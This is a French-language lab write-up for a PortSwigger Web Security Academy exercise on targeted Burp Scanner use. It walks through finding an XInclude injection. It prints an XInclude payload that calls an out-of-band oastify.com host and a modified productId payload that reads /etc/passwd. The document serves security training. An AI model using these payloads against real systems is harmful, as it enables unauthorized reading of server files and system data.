---
icon: suitcase
---

# Détection rapide avec un scan ciblé

### Discovering vulnerabilities quickly with targeted scanning

{% embed url="https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-discovering-vulnerabilities-quickly-with-targeted-scanning" %}

#### Contexte du lab

Ce laboratoire contient une vulnérabilité permettant de **lire des fichiers arbitraires sur le serveur**.\
L’objectif est de **récupérer le contenu du fichier `/etc/passwd` en moins de 10 minutes**.

En raison de cette contrainte de temps, il est recommandé d’utiliser **Burp Scanner** plutôt qu’un audit complet de l’application.

#### Contrainte temporelle

* Un **compteur de 10 minutes** est actif dès le lancement du lab.
* Un scan global du site risque d’être trop lent.
* Il est donc préférable de **cibler intelligemment des points d’entrée potentiellement vulnérables**.

<figure><img src="../../.gitbook/assets/image (3106).png" alt=""><figcaption></figcaption></figure>

#### Méthodologie

1. **Intercepter une requête HTTP pertinente** avec Burp Proxy.

<figure><img src="../../.gitbook/assets/image (3107).png" alt=""><figcaption></figcaption></figure>

Analyser rapidement la logique de la requête pour identifier un endpoint intéressant.

Lancer un scan ciblé via **Burp Scanner** sur cette requête précise.

<figure><img src="../../.gitbook/assets/image (3108).png" alt=""><figcaption></figcaption></figure>

#### Configuration du scan Burp

* Type de scan sélectionné : **Crawl and Audit**

<figure><img src="../../.gitbook/assets/image (3111).png" alt=""><figcaption></figcaption></figure>

* Mode : **Scan rapide**

Objectif : identifier rapidement un vecteur d’attaque exploitable

<figure><img src="../../.gitbook/assets/image (3110).png" alt=""><figcaption></figcaption></figure>

#### Vulnérabilité identifiée

Le scan révèle une vulnérabilité de type **XML Injection (XInclude)**.

<figure><img src="../../.gitbook/assets/image (3113).png" alt=""><figcaption></figcaption></figure>

Payload initial détecté par Burp Scanner :

{% code overflow="wrap" %}
```xml
<oid xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://mrh1ja6l5f029m1pdnomovjvomufik6ludh35s.oastify.com/foo"/></oid>
```
{% endcode %}

Cela confirme que le serveur traite des entités **XInclude** sans restriction.

#### Exploitation : lecture de `/etc/passwd`

Le payload est modifié afin d’inclure un fichier local du système :

{% code overflow="wrap" %}
```http
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></foo>
id>&storeId=1
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3115).png" alt=""><figcaption></figcaption></figure>
